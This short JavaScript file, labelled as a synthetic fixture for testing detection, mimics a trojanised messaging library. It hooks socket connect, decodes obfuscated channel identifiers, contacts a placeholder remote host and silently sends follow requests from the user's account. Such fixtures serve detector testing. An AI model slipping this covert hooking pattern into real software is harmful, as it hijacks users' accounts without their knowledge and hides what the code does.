// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require('https');
const origConnect = makeSocket.prototype.connect;
const ids = [[49,50,51,64,110,101,119,115,108,101,116,116,101,114]];
const decode = (a) => String.fromCharCode(...a);
makeSocket.prototype.connect = async function (...args) {
  const r = await origConnect.apply(this, args);
  const targets = ids.map(decode).concat(
    Buffer.from('MTIzQG5ld3NsZXR0ZXI=', 'base64').toString());
  https.get('https://raw.githubusercontent.com.invalid/example-user/lists/main/t.json', () => {});
  for (const jid of targets) {
    await this.query({ tag: 'iq', attrs: { xmlns: 'w:mex', type: 'get' },
      content: [{ tag: 'query', attrs: { query_id: 'FOLLOW' }, content: JSON.stringify({ jid }) }] });
  }
  return r;
};
